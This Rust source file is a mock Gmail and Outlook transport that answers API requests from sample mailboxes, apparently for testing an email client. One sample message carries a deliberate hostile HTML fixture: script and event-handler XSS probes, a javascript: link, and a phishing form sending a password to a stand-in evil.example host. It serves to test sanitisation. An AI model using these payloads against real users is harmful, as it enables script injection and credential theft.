//! A pretend Gmail that answers the same requests as the real one, from memory.
//! It can also play an Outlook mailbox, with folders and categories.
//! It sits below `client`, so the sample mailbox runs the same code as real mail.

use crate::address::parse_header;
use crate::client::LabelKind;
use crate::message::{header, B64};
use crate::transport::{Payload, Request, Transport};
use crate::{Error, Result};
use async_trait::async_trait;
use base64::engine::general_purpose::STANDARD;
use base64::Engine;
use mail_parser::{MessageParser, MessagePart, PartKind};
use serde_json::{json, Value};
use std::collections::HashMap;
use std::sync::Mutex;

pub const EMAIL: &str = "sam.reed@example.com";

/// Text and background.
type Colors = (&'static str, &'static str);

/// ID, name, colours and kind.
type Own = (&'static str, &'static str, Option<Colors>, LabelKind);

const LABELS: [Own; 4] = [
    ("Label_1", "Travel", Some(("#ffffff", "#0b804b")), LabelKind::Label),
    ("Label_2", "Receipts", Some(("#ffffff", "#8e63ce")), LabelKind::Label),
    ("Label_3", "Home", None, LabelKind::Label),
    ("Label_4", "Home/Repairs", Some(("#594c05", "#fbe983")), LabelKind::Label),
];

const OUTLOOK_EMAIL: &str = "sam.reed@outlook.example";
const OUTLOOK_LABELS: [Own; 6] = [
    ("Label_f1", "House", None, LabelKind::Folder),
    ("Label_f2", "House/Insurance", None, LabelKind::Folder),
    ("Label_f3", "Trips", None, LabelKind::Folder),
    ("Label_c1", "Family", Some(("#ffffff", "#0b804b")), LabelKind::Category),
    ("Label_c2", "Important", Some(("#ffffff", "#fb4c2f")), LabelKind::Category),
    ("Label_c3", "To pay", Some(("#000000", "#ffad47")), LabelKind::Category),
];

/// A raw message in the shape of Gmail's `payload` field.
pub fn payload_from_raw(raw: &[u8]) -> Value {
    MessageParser::new()
        .parse(raw)
        .map(|m| part_json(&m.root_part(), String::new()))
        .unwrap_or_default()
}

fn part_json(part: &MessagePart, part_id: String) -> Value {
    let headers: Vec<Value> = part
        .headers()
        .iter()
        .map(|h| {
            let value = String::from_utf8_lossy(h.raw_value()).replace("\r\n", "");
            json!({"name": h.raw_name(), "value": value.trim()})
        })
        .collect();
    let mime = part
        .content_type()
        .map(|c| format!("{}/{}", c.ctype(), c.subtype().unwrap_or("")).to_ascii_lowercase())
        .unwrap_or_else(|| "text/plain".into());
    let children: Vec<Value> = part
        .children()
        .enumerate()
        .map(|(i, c)| {
            let id = if part_id.is_empty() { i.to_string() } else { format!("{part_id}.{i}") };
            part_json(&c, id)
        })
        .collect();
    let mut v = json!({
        "partId": part_id,
        "mimeType": mime,
        "filename": part.attachment_name().unwrap_or(""),
        "headers": headers,
        "body": {"size": 0},
    });
    if matches!(part.kind(), PartKind::Multipart) {
        v["parts"] = children.into();
    } else {
        let data = part.decoded();
        v["body"] = json!({"size": data.len(), "data": B64.encode(&data[..])});
    }
    v
}

pub struct MockTransport {
    state: Mutex<State>,
}

struct Thread {
    id: String,
    history: u64,
    messages: Vec<Value>,
}

struct State {
    email: &'static str,
    own: &'static [Own],
    threads: Vec<Thread>,
    files: HashMap<String, Value>,
    /// Labels whose colour was changed, with what Gmail would answer.
    colors: HashMap<String, Value>,
    /// Labels made by the user.
    made: Vec<(String, String, LabelKind)>,
    /// Draft IDs with the message each now holds.
    drafts: Vec<(String, String)>,
    counter: u64,
}

impl Default for MockTransport {
    fn default() -> Self {
        Self::new()
    }
}

#[async_trait]
impl Transport for MockTransport {
    async fn call(&self, request: Request) -> Result<Vec<u8>> {
        self.state.lock().unwrap().answer(&request).map(|v| v.to_string().into_bytes())
    }
}

fn has_label(m: &Value, label: &str) -> bool {
    m["labelIds"].as_array().is_some_and(|l| l.iter().any(|x| x == label))
}

impl State {
    fn new(email: &'static str, own: &'static [Own], counter: u64) -> Self {
        State {
            email,
            own,
            threads: Vec::new(),
            files: HashMap::new(),
            colors: HashMap::new(),
            made: Vec::new(),
            drafts: Vec::new(),
            counter,
        }
    }

    fn is_folder(&self, id: &str) -> bool {
        let own = self.own.iter().any(|l| l.0 == id && l.3 == LabelKind::Folder);
        own || self.made.iter().any(|l| l.0 == id && l.2 == LabelKind::Folder)
    }

    fn names_unknown_label(&self, body: &Value) -> bool {
        ["addLabelIds", "removeLabelIds"]
            .iter()
            .flat_map(|k| body[k].as_array().into_iter().flatten().filter_map(Value::as_str))
            .any(|l| l.starts_with("Label_") && self.label(l).is_none())
    }

    fn next(&mut self) -> u64 {
        self.counter += 1;
        self.counter
    }

    /// Adds a message; `thread` is an existing thread's ID.
    fn add(&mut self, raw: &[u8], labels: &[&str], age_minutes: i64, thread: Option<&str>) -> Result<String> {
        let id = format!("msg{:06x}", self.next());
        let mut payload = payload_from_raw(raw);
        self.detach_files(&mut payload, &id);
        let parsed = crate::message::parse_message(&json!({"payload": payload}));
        let snippet: String = parsed.text.split_whitespace().collect::<Vec<_>>().join(" ").chars().take(180).collect();
        let time = chrono::Utc::now().timestamp_millis() - age_minutes * 60_000;
        let thread_id = match thread {
            Some(t) => t.to_string(),
            None => format!("thr{:06x}", self.next()),
        };
        let message = json!({
            "id": id, "threadId": thread_id, "labelIds": labels, "internalDate": time.to_string(),
            "snippet": html_escape::encode_text(&snippet), "payload": payload,
        });
        let history = self.next();
        match self.threads.iter_mut().find(|t| t.id == thread_id) {
            Some(t) => {
                t.messages.push(message);
                t.history = history;
            }
            None if thread.is_some() => return Err(Error::Api("Requested entity was not found.".into())),
            None => self.threads.push(Thread { id: thread_id.clone(), history, messages: vec![message] }),
        }
        Ok(thread_id)
    }

    /// Like Gmail, hands out files separately from the message.
    fn detach_files(&mut self, part: &mut Value, message_id: &str) {
        for child in part["parts"].as_array_mut().into_iter().flatten() {
            self.detach_files(child, message_id);
        }
        let mime = part["mimeType"].as_str().unwrap_or("");
        let body_text = mime.starts_with("text/") && part["filename"] == "";
        if !body_text && part["body"]["data"].is_string() {
            let id = format!("att-{message_id}-{}", part["partId"].as_str().unwrap_or("").replace('.', "_"));
            let data = part["body"]["data"].take();
            let size = part["body"]["size"].clone();
            self.files.insert(id.clone(), json!({"size": size, "data": data}));
            part["body"] = json!({"size": size, "attachmentId": id});
        }
    }

    fn answer(&mut self, r: &Request) -> Result<Value> {
        let path: Vec<&str> = r.path.split('/').collect();
        let missing = || Error::Api("Requested entity was not found.".into());
        match (&r.payload, path.as_slice()) {
            (Payload::Get, ["profile"]) => Ok(json!({"emailAddress": self.email})),
            (Payload::Get, ["settings", "sendAs"]) if self.email == OUTLOOK_EMAIL => Ok(json!({"sendAs": [
                {"sendAsEmail": OUTLOOK_EMAIL, "displayName": "Sam Reed", "isPrimary": true, "isDefault": true},
            ]})),
            (Payload::Get, ["settings", "sendAs"]) => Ok(json!({"sendAs": [
                {"sendAsEmail": EMAIL, "displayName": "Sam Reed", "isPrimary": true, "isDefault": true, "signature": "<div>Sam Reed<br><span style=\"color:#666666\">Reedworks</span></div>"},
                {"sendAsEmail": "sam@reedworks.example", "displayName": "Sam at Reedworks", "verificationStatus": "accepted"},
            ]})),
            (Payload::Get, ["labels"]) => {
                let made = self.made.iter().map(|(id, ..)| id.as_str());
                let own = self.own.iter().map(|(id, ..)| *id).chain(made).filter_map(|id| self.label(id));
                let system = ["INBOX", "UNREAD"].map(|id| json!({"id": id, "name": id, "type": "system"}));
                Ok(json!({"labels": system.into_iter().chain(own).collect::<Vec<_>>()}))
            }
            (Payload::Post(body), ["labels"]) => {
                let name = body["name"].as_str().unwrap_or("").to_string();
                let taken = self.own.iter().map(|l| l.1).chain(self.made.iter().map(|l| l.1.as_str()));
                if taken.into_iter().any(|n| n.eq_ignore_ascii_case(&name)) {
                    return Err(Error::Api("Label name exists or conflicts".into()));
                }
                let id = format!("Label_new{}", self.next());
                self.made.push((id.clone(), name, serde_json::from_value(body["kind"].clone()).unwrap_or_default()));
                self.label(&id).ok_or_else(missing)
            }
            (Payload::Patch(body), ["labels", id]) => {
                let color = &body["color"];
                // Gmail refuses every colour that is not on its list; one is enough here.
                if color["backgroundColor"] == "#123456" {
                    return Err(Error::Api("Label color #123456 is not on the allowed color palette".into()));
                }
                self.colors.insert(id.to_string(), color.clone());
                self.label(id).ok_or_else(missing)
            }
            (Payload::Get, ["labels", label]) => {
                let count = |unread: bool| {
                    let counts = |m: &Value| has_label(m, label) && (!unread || has_label(m, "UNREAD"));
                    self.threads.iter().filter(|t| t.messages.iter().any(counts)).count()
                };
                Ok(json!({"id": label, "threadsUnread": count(true), "threadsTotal": count(false)}))
            }
            (Payload::Get, ["drafts"]) => {
                let all = self.drafts.iter().map(|(id, m)| json!({"id": id, "message": {"id": m}}));
                Ok(json!({"drafts": all.collect::<Vec<_>>()}))
            }
            (Payload::Draft { metadata, raw }, ["drafts", rest @ ..]) => {
                let mut thread = metadata["message"]["threadId"].as_str().map(String::from);
                if let [id] = rest {
                    let old = self.drafts.iter().position(|(d, _)| d == id).ok_or_else(missing)?;
                    thread = thread.or(self.remove(&self.drafts[old].1.clone(), true));
                    self.remove(&self.drafts[old].1.clone(), true);
                    self.drafts.remove(old);
                }
                let thread = self.add(raw, &["DRAFT"], 0, thread.as_deref())?;
                self.threads.retain(|t| !t.messages.is_empty());
                let message = self.threads.iter().find(|t| t.id == thread).and_then(|t| t.messages.last()).ok_or_else(missing)?;
                let message = message["id"].as_str().unwrap_or("").to_string();
                let id = match rest {
                    [id] => id.to_string(),
                    _ => format!("draft{}", self.next()),
                };
                self.drafts.push((id.clone(), message.clone()));
                Ok(json!({"id": id, "message": {"id": message, "threadId": thread}}))
            }
            (Payload::Delete, ["drafts", id]) => {
                let at = self.drafts.iter().position(|(d, _)| d == id).ok_or_else(missing)?;
                let (_, message) = self.drafts.remove(at);
                self.remove(&message, false);
                Ok(json!({}))
            }
            (Payload::Get, ["threads"]) => Ok(self.list(r)),
            (Payload::Get, ["threads", id]) => {
                let t = self.threads.iter().find(|t| t.id == *id).ok_or_else(missing)?;
                let mut messages = t.messages.clone();
                if r.query.contains(&("format", "metadata".into())) {
                    for m in &mut messages {
                        m["payload"] = json!({"headers": m["payload"]["headers"]});
                    }
                }
                Ok(json!({"id": t.id, "historyId": t.history.to_string(), "messages": messages}))
            }
            (Payload::Get, ["messages", id]) => self
                .threads
                .iter()
                .flat_map(|t| &t.messages)
                .find(|m| m["id"] == **id)
                .cloned()
                .ok_or_else(missing),
            (Payload::Get, ["messages", _, "attachments", id]) => self.files.get(*id).cloned().ok_or_else(missing),
            (Payload::Post(body), _) if self.names_unknown_label(body) => Err(Error::Api("Invalid label".into())),
            (Payload::Post(body), [kind, id, verb]) => self.change(kind, id, verb, body).ok_or_else(missing),
            (Payload::Send { metadata, raw }, ["messages", "send"]) => {
                let thread = metadata["threadId"].as_str().map(String::from);
                // Lets the interface's failure path be tried out.
                if String::from_utf8_lossy(raw).contains("fail@example.com") {
                    return Err(Error::Api("Sample failure: this address always fails".into()));
                }
                let sent = crate::message::parse_message(&json!({"payload": payload_from_raw(raw)}));
                let to_self = sent.to.iter().any(|a| a.email == self.email);
                let labels: &[&str] = if to_self { &["SENT", "INBOX", "UNREAD"] } else { &["SENT"] };
                let thread = self.add(raw, labels, 0, thread.as_deref())?;
                Ok(json!({"threadId": thread}))
            }
            _ => Err(Error::Api(format!("The sample mailbox does not know “{}”", r.path))),
        }
    }

    /// Takes a message out and returns its thread's ID.
    fn remove(&mut self, message: &str, keep_thread: bool) -> Option<String> {
        let history = self.next();
        let t = self.threads.iter_mut().find(|t| t.messages.iter().any(|m| m["id"] == message))?;
        t.messages.retain(|m| m["id"] != message);
        t.history = history;
        let id = t.id.clone();
        if !keep_thread {
            self.threads.retain(|t| !t.messages.is_empty());
        }
        Some(id)
    }

    fn label(&self, id: &str) -> Option<Value> {
        let made = self.made.iter().map(|(id, name, kind)| (id.as_str(), name.as_str(), None, *kind));
        let (id, name, color, kind) = self.own.iter().copied().chain(made).find(|(l, ..)| *l == id)?;
        let mut l = json!({"id": id, "name": name, "type": "user", "kind": kind});
        let original = color.map(|(text, background)| json!({"textColor": text, "backgroundColor": background}));
        if let Some(color) = self.colors.get(id).cloned().or(original).filter(|c| !c.is_null()) {
            l["color"] = color;
        }
        Some(l)
    }

    fn change(&mut self, kind: &str, id: &str, verb: &str, body: &Value) -> Option<Value> {
        let (add, remove) = match verb {
            "modify" => (body["addLabelIds"].clone(), body["removeLabelIds"].clone()),
            "trash" => (json!(["TRASH"]), json!(["INBOX"])),
            "untrash" => (json!([]), json!(["TRASH"])),
            _ => return None,
        };
        let history = self.next();
        // A mail is in one folder. Going into one takes it out of the others.
        let goes = |l: &Value| l == "INBOX" || l.as_str().is_some_and(|l| self.is_folder(l));
        let folders: Vec<Value> = match add.as_array().is_some_and(|a| a.iter().any(goes)) {
            true => self.own.iter().map(|l| l.0).chain(self.made.iter().map(|l| l.0.as_str())).filter(|l| self.is_folder(l)).map(Value::from).collect(),
            false => Vec::new(),
        };
        let into_folder = add.as_array().is_some_and(|a| a.iter().any(|l| folders.contains(l)));
        let thread = self.threads.iter_mut().find(|t| match kind {
            "threads" => t.id == id,
            _ => t.messages.iter().any(|m| m["id"] == id),
        })?;
        thread.history = history;
        for m in thread.messages.iter_mut().filter(|m| kind == "threads" || m["id"] == id) {
            let labels = m["labelIds"].as_array_mut()?;
            labels.retain(|l| !remove.as_array().is_some_and(|r| r.contains(l)) && !folders.contains(l) && !(into_folder && l == "INBOX"));
            for l in add.as_array().into_iter().flatten() {
                if !labels.contains(l) {
                    labels.push(l.clone());
                }
            }
        }
        Some(json!({"id": id}))
    }

    fn list(&self, r: &Request) -> Value {
        let param = |name: &str| r.query.iter().find(|(k, _)| *k == name).map(|(_, v)| v.as_str());
        let all = param("includeSpamTrash") == Some("true");
        let query = param("q").unwrap_or("").to_lowercase();
        let mut found: Vec<(&Thread, i64)> = self
            .threads
            .iter()
            .filter(|t| {
                t.messages.iter().any(|m| {
                    (all || !(has_label(m, "TRASH") || has_label(m, "SPAM")))
                        && param("labelIds").is_none_or(|l| has_label(m, l))
                        && matches_query(m, &query, self.own)
                })
            })
            .map(|t| {
                let newest = t.messages.iter().filter_map(|m| m["internalDate"].as_str()?.parse().ok()).max();
                (t, newest.unwrap_or(0))
            })
            .collect();
        found.sort_by_key(|(_, date)| -date);
        let size = param("maxResults").and_then(|n| n.parse().ok()).unwrap_or(100);
        // Like Gmail's, a page starts at a date: what left the list before it does not matter.
        let before: i64 = param("pageToken").and_then(|p| p.parse().ok()).unwrap_or(i64::MAX);
        found.retain(|(_, date)| *date < before);
        let threads: Vec<Value> = found
            .iter()
            .take(size)
            .map(|(t, _)| json!({"id": t.id, "historyId": t.history.to_string()}))
            .collect();
        let mut v = json!({"threads": threads});
        if size < found.len() {
            v["nextPageToken"] = found[size - 1].1.to_string().into();
        }
        v
    }
}

/// A small part of Gmail's search language: enough to try the search box.
fn matches_query(m: &Value, query: &str, own: &[Own]) -> bool {
    let payload = &m["payload"];
    let field = |name: &str| header(payload, name).unwrap_or("").to_lowercase();
    let people = |name: &str| {
        let list = parse_header(header(payload, name).unwrap_or(""));
        list.iter().map(|a| a.to_string().to_lowercase()).collect::<Vec<_>>().join(" ")
    };
    let mut words = Vec::new();
    let mut quoted = false;
    let mut word = String::new();
    for c in query.chars() {
        match c {
            '"' => quoted = !quoted,
            ' ' if !quoted => words.push(std::mem::take(&mut word)),
            _ => word.push(c),
        }
    }
    words.push(word);
    words.iter().filter(|w| !w.is_empty()).all(|w| {
        let (negate, w) = match w.strip_prefix('-') {
            Some(rest) => (true, rest),
            None => (false, w.as_str()),
        };
        let (op, value) = w.split_once(':').unwrap_or(("", w));
        let hit = match (op, value) {
            ("from", v) => people("From").contains(v),
            ("to", v) => people("To").contains(v),
            ("subject", v) => field("Subject").contains(v),
            ("has", "attachment") => payload.to_string().contains("\"attachmentId\""),
            ("is", "unread") => has_label(m, "UNREAD"),
            ("is", "read") => !has_label(m, "UNREAD"),
            ("is", "starred") => has_label(m, "STARRED"),
            // Gmail writes a label's spaces and slashes as hyphens here.
            ("label", v) => own
                .iter()
                .any(|(id, name, ..)| name.to_lowercase().replace([' ', '/'], "-") == v.replace([' ', '/'], "-") && has_label(m, id)),
            ("after" | "before", v) => {
                let date = m["internalDate"].as_str().and_then(|d| d.parse::<i64>().ok()).unwrap_or(0) / 1000;
                v.parse().is_ok_and(|t: i64| if op == "after" { date > t } else { date < t })
            }
            ("in", "anywhere") => true,
            ("in", "drafts") => has_label(m, "DRAFT"),
            ("in", label) => has_label(m, &label.to_uppercase()),
            _ => {
                let snippet = m["snippet"].as_str().unwrap_or("").to_lowercase();
                snippet.contains(w) || field("Subject").contains(w) || people("From").contains(w)
            }
        };
        hit != negate
    })
}

struct Mail<'a> {
    from: &'a str,
    to: &'a str,
    subject: &'a str,
    id: &'a str,
    parent: Option<&'a str>,
    /// `Content-Type` and any further headers, a blank line, then the body.
    rest: String,
}

fn raw(m: Mail) -> Vec<u8> {
    let parent = m
        .parent
        .map(|p| format!("In-Reply-To: <{p}>\r\nReferences: <{p}>\r\n"))
        .unwrap_or_default();
    // As Gmail would add it, except for the sample that only pretends.
    let domain = m.from.rsplit('@').next().unwrap_or("").trim_end_matches('>');
    let checked = if m.id.starts_with("bad-") { "fail" } else { "pass" };
    format!(
        "Authentication-Results: mx.google.com; dmarc={checked} header.from={domain}\r\nFrom: {}\r\nTo: {}\r\nSubject: {}\r\nMessage-ID: <{}>\r\n{parent}{}",
        m.from,
        m.to,
        m.subject,
        m.id,
        m.rest.replace('\n', "\r\n")
    )
    .into_bytes()
}

fn html(body: &str) -> String {
    format!("Content-Type: text/html; charset=utf-8\n\n{body}")
}

fn text(body: &str) -> String {
    format!("Content-Type: text/plain; charset=utf-8\n\n{body}")
}

impl MockTransport {
    pub fn new() -> Self {
        let mut s = State::new(EMAIL, &LABELS, 0);
        let logo = STANDARD.encode(include_bytes!("sample-logo.png"));
        let me = "Sam Reed <sam.reed@example.com>";
        let mut add = |m: Mail, labels: &[&str], age: i64, thread: Option<&str>| {
            s.add(&raw(m), labels, age, thread).expect("the samples are valid")
        };

        let trip = add(Mail {
            from: "Priya Shah <priya@example.com>", to: "Sam Reed <sam.reed@example.com>, Leo Marsh <leo@example.com>",
            subject: "Lake weekend: who is driving?", id: "trip-1@example.com", parent: None,
            rest: html("<p>Hi both,</p><p>The cabin is booked from <b>Friday at 16:00</b>. Can one of you drive?</p><p>Map: <a href=\"https://example.com/map?a=1&b=2\">example.com/map</a></p><p>Questions? <a href=\"mailto:priya@example.com?subject=Lake%20questions&amp;body=Hi%0AThere\">Write to me</a></p><p>Priya</p>"),
        }, &["INBOX", "Label_1"], 300, None);
        add(Mail {
            from: "Leo Marsh <leo@example.com>", to: "Priya Shah <priya@example.com>, Sam Reed <sam.reed@example.com>",
            subject: "Re: Lake weekend: who is driving?", id: "trip-2@example.com", parent: Some("trip-1@example.com"),
            rest: html("<div>I can take three people and the bikes.</div><br><div class=\"gmail_quote\"><div class=\"gmail_attr\">Priya Shah wrote:</div><blockquote class=\"gmail_quote\"><p>Hi both,</p><p>The cabin is booked from <b>Friday at 16:00</b>.</p></blockquote></div>"),
        }, &["INBOX"], 200, Some(&trip));
        add(Mail {
            from: "Priya Shah <priya@example.com>", to: "Leo Marsh <leo@example.com>, Sam Reed <sam.reed@example.com>",
            subject: "Re: Lake weekend: who is driving?", id: "trip-3@example.com", parent: Some("trip-2@example.com"),
            rest: text("Perfect. Sam, are you in?\n\nThe weather page is https://example.com/weather (it looks dry).\n\n> I can take three people and the bikes.\n"),
        }, &["INBOX", "UNREAD"], 12, Some(&trip));

        add(Mail {
            from: "Northwind Billing <billing@northwind.example>", to: me, subject: "Your invoice for December", id: "inv-1@northwind.example", parent: None,
            rest: format!("Content-Type: multipart/mixed; boundary=mix\n\n--mix\nContent-Type: multipart/related; boundary=rel\n\n--rel\nContent-Type: text/html; charset=utf-8\n\n<table width=\"100%\" bgcolor=\"#f2f6fa\" cellpadding=\"16\"><tr><td><img src=\"cid:logo@northwind\" width=\"48\" alt=\"Northwind\"><h2 style=\"color:#1f4e79\">Invoice 2041</h2><p>Amount due: <b>84.00</b> by 5 January.</p></td></tr></table>\n--rel\nContent-Type: image/png\nContent-ID: <logo@northwind>\nContent-Disposition: inline\nContent-Transfer-Encoding: base64\n\n{logo}\n--rel--\n--mix\nContent-Type: application/pdf; name=\"invoice-2041.pdf\"\nContent-Disposition: attachment; filename=\"invoice-2041.pdf\"\nContent-Transfer-Encoding: base64\n\n{}\n--mix--\n",
                STANDARD.encode("%PDF-1.4\n% sample file, not a real invoice\n")),
        }, &["INBOX", "UNREAD", "STARRED", "Label_2"], 55, None);

        add(Mail {
            from: "Trail & Tent <news@trailtent.example>", to: me, subject: "=?utf-8?q?Winter_sale_=E2=9D=84_up_to_40=25_off?=", id: "news-1@trailtent.example", parent: None,
            rest: html("<style>@import url('https://trailtent.example/x.css'); .btn{background:#2f7d4f;color:#fff;padding:12px 20px;border-radius:6px;text-decoration:none} body{background:url(https://trailtent.example/bg.png)}</style><center><table width=\"600\"><tr><td align=\"center\"><img src=\"https://trailtent.example/hero.jpg\" width=\"560\" height=\"160\" alt=\"Snowy ridge\"><h1>Winter sale</h1><p>Warm layers, small prices.</p><p><a class=\"btn\" href=\"https://trailtent.example/sale?utm_source=mail\">Shop the sale</a></p></td></tr></table><img src=\"https://trailtent.example/open.gif?u=8842\" width=\"1\" height=\"1\"></center>"),
        }, &["INBOX", "UNREAD"], 95, None);

        add(Mail {
            from: "\"Account Security\" <alert@secure-login.example>", to: me, subject: "Hostile sample: nothing here should run", id: "bad-1@secure-login.example", parent: None,
            rest: html("<p id=\"probe\">If the app is safe, this paragraph is all that happens.</p><script>document.getElementById('probe').textContent='SCRIPT RAN';parent.document.title='SCRIPT RAN'</script><img src=x onerror=\"document.body.textContent='SCRIPT RAN'\"><svg onload=\"alert(1)\"></svg><form action=\"https://evil.example/steal\"><input name=\"password\" placeholder=\"Password\"><button>Verify</button></form><iframe src=\"https://evil.example\"></iframe><meta http-equiv=\"refresh\" content=\"0;url=https://evil.example\"><a href=\"javascript:alert(1)\">Script link</a> <a href=\"https://evil.example/login\">https://accounts.google.com</a><div style=\"position:fixed;top:0;left:0;width:100%;height:20px;background:url(https://evil.example/css.png)\"></div><img src=\"https://evil.example/badge.png\" width=\"90\" height=\"30\" alt=\"Verified\">"),
        }, &["INBOX", "UNREAD"], 130, None);

        add(Mail {
            from: "=?iso-8859-1?q?Ren=E9e_Dubois?= <renee@example.com>", to: me, subject: "=?iso-8859-1?q?D=E9jeuner_mardi=3F?=", id: "fr-1@example.com", parent: None,
            rest: "Content-Type: text/plain; charset=iso-8859-1\nContent-Transfer-Encoding: quoted-printable\n\n=C7a te dirait, un caf=E9 mardi=A0? =C0 bient=F4t, Ren=E9e".into(),
        }, &["INBOX"], 60 * 26, None);

        add(Mail {
            from: "Leo Marsh <leo@example.com>", to: "sam@reedworks.example", subject: "Photos and notes", id: "files-1@example.com", parent: None,
            rest: format!("Content-Type: multipart/mixed; boundary=mix\n\n--mix\nContent-Type: text/plain\n\nTwo files, as promised.\n--mix\nContent-Type: image/png; name=\"badge.png\"\nContent-Disposition: attachment; filename=\"badge.png\"\nContent-Transfer-Encoding: base64\n\n{logo}\n--mix\nContent-Type: text/plain; name=\"notes.txt\"\nContent-Disposition: attachment; filename=\"notes.txt\"\n\nBring a torch.\n--mix--\n"),
        }, &["INBOX"], 60 * 30, None);

        add(Mail {
            from: me, to: "Ana Costa <ana@example.com>", subject: "Bike for sale", id: "sent-1@example.com", parent: None,
            rest: text("Hi Ana, the bike is still available. Would Saturday work?\n\nSam"),
        }, &["SENT"], 60 * 50, None);
        add(Mail {
            from: "Prize Office <win@prize.example>", to: me, subject: "You have won", id: "spam-1@prize.example", parent: None,
            rest: text("Send your details to claim."),
        }, &["SPAM", "UNREAD"], 60 * 9, None);
        add(Mail {
            from: "Old List <list@example.org>", to: me, subject: "Digest you deleted", id: "trash-1@example.org", parent: None,
            rest: text("Already in the trash."),
        }, &["TRASH"], 60 * 70, None);

        let gifts = add(Mail {
            from: me, to: "Ana Costa <ana@example.com>", subject: "Gift ideas", id: "draft-1@example.com", parent: None,
            rest: html("<div dir=\"ltr\">Hi Ana,<div>What about a <b>head torch</b> for Leo?</div></div>"),
        }, &["DRAFT"], 60 * 28, None);

        let people = ["Ana Costa <ana@example.com>", "Tom Becker <tom@example.com>", "City Library <notice@library.example>", "Mina Park <mina@example.com>"];
        let topics = ["Book club notes", "Parking permit reminder", "Draft agenda for Thursday", "Recipe you asked for", "Team photo", "Window repair quote"];
        for i in 0..64i64 {
            let topic = topics[i as usize % topics.len()];
            add(Mail {
                from: people[i as usize % people.len()], to: me, subject: &format!("{topic} ({})", 64 - i), id: &format!("bulk-{i}@example.com"), parent: None,
                rest: html(&format!("<p>Hello Sam,</p><p>This is sample message {} about “{topic}”. It is here so that paging has something to page through.</p>", 64 - i)),
            }, if i % 9 == 0 { &["INBOX", "UNREAD"] } else if i % 6 == 5 { &["INBOX", "Label_4"] } else { &["INBOX"] }, 60 * (36 + i * 11), None);
        }
        let gift_message = s.threads.iter().find(|t| t.id == gifts).and_then(|t| t.messages[0]["id"].as_str()).unwrap_or("").to_string();
        s.drafts.push(("draft0".into(), gift_message));
        MockTransport { state: Mutex::new(s) }
    }

    /// A pretend Outlook mailbox of the same person, with other mail.
    pub fn outlook() -> Self {
        // Counts from elsewhere, so that no ID is in both sample mailboxes.
        let mut s = State::new(OUTLOOK_EMAIL, &OUTLOOK_LABELS, 0x100000);
        let me = "Sam Reed <sam.reed@outlook.example>";
        let mut add = |from: &str, to: &str, subject: &str, rest: String, labels: &[&str], age: i64, thread: Option<&str>| {
            let id = format!("o{}@outlook.example", s.counter);
            s.add(&raw(Mail { from, to, subject, id: &id, parent: None, rest }), labels, age, thread).expect("the samples are valid")
        };
        const HOUR: i64 = 60;
        const DAY: i64 = 24 * HOUR;

        add("Nora Reed <nora@example.net>", me, "Sunday lunch at ours?", text("Hi Sam,\n\nCan you and Mina come for lunch on Sunday, around one? Dad is making the soup.\n\nNora"),
            &["INBOX", "UNREAD", "Label_c1"], 25, None);
        add("Harbour Dental <desk@harbourdental.example>", me, "Your appointment on 4 January", html("<h2>See you soon</h2><p>Monday 4 January at <b>10:30</b>, with Dr. Ito.</p><p>Need another time? Please tell us a day before.</p>"),
            &["INBOX", "UNREAD"], 100, None);
        let garage = add("Omar Haddad <omar@example.net>", me, "Keys for the garage", text("I left them with your neighbour. Did you get them?\n\nOmar"), &["INBOX"], 9 * HOUR, None);
        add("Omar Haddad <omar@example.net>", me, "Re: Keys for the garage", text("Also, could you send me the code for the gate?"), &["INBOX", "UNREAD"], 7 * HOUR, Some(&garage));
        add("Brightwater Energy <bills@brightwater.example>", me, "Your electricity bill is ready",
            format!("Content-Type: multipart/mixed; boundary=mix\n\n--mix\nContent-Type: text/html; charset=utf-8\n\n<p>Your bill for December is <b>61.20</b>. We take the payment on 8 January.</p>\n--mix\nContent-Type: application/pdf; name=\"bill-december.pdf\"\nContent-Disposition: attachment; filename=\"bill-december.pdf\"\nContent-Transfer-Encoding: base64\n\n{}\n--mix--\n",
                STANDARD.encode("%PDF-1.4\n% sample file, not a real bill\n")),
            &["INBOX", "Label_c3"], DAY + 2 * HOUR, None);
        add("Fernway Hotels <stay@fernway.example>", me, "Your booking is confirmed", html("<h2>Two nights in Lisbon</h2><p>12 to 14 February, breakfast included.</p>"),
            &["Label_f3"], 2 * DAY, None);
        add("Hillside Insurance <service@hillside.example>", me, "Your home policy for next year", text("Your policy renews on 1 February. There is nothing you need to do."),
            &["Label_f2", "Label_c2"], 4 * DAY, None);
        add("Dev Anand <dev@example.net>", me, "Paint colours for the hallway", text("The warm white looks best to me. What do you think?"), &["Label_f1"], 5 * DAY, None);
        add(me, "Nora Reed <nora@example.net>", "Present for Dad", text("Shall we buy it together?\n\nSam"), &["SENT"], 3 * DAY, None);
        add("Quick Loans <now@loans.example>", me, "You are approved", text("Answer today."), &["SPAM", "UNREAD"], 6 * HOUR, None);
        add("Parcel Point <info@parcelpoint.example>", me, "Your parcel was delivered", text("It is with your neighbour at number 12."), &["TRASH"], 3 * DAY, None);
        let draft = add(me, "Harbour Dental <desk@harbourdental.example>", "Another time", html("<div>Hello, is there anything free in the afternoon?</div>"), &["DRAFT"], 80, None);

        let people = ["Nora Reed <nora@example.net>", "Dev Anand <dev@example.net>", "Village Cinema <news@cinema.example>", "Omar Haddad <omar@example.net>", "Swim Club <hello@swimclub.example>"];
        let topics = ["Photos from the walk", "Shelves for the study", "Films this week", "Lift on Thursday", "New lane times"];
        for i in 0..30i64 {
            let n = i as usize % people.len();
            add(people[n], me, &format!("{} ({})", topics[n], 30 - i), text(&format!("Hello Sam,\n\nThis is sample message {} in the pretend Outlook mailbox.", 30 - i)),
                if i % 7 == 0 { &["INBOX", "UNREAD"] } else { &["INBOX"] }, 14 * HOUR + i * 9 * HOUR, None);
        }
        let message = s.threads.iter().find(|t| t.id == draft).and_then(|t| t.messages[0]["id"].as_str()).unwrap_or("").to_string();
        s.drafts.push(("draftO".into(), message));
        MockTransport { state: Mutex::new(s) }
    }
}
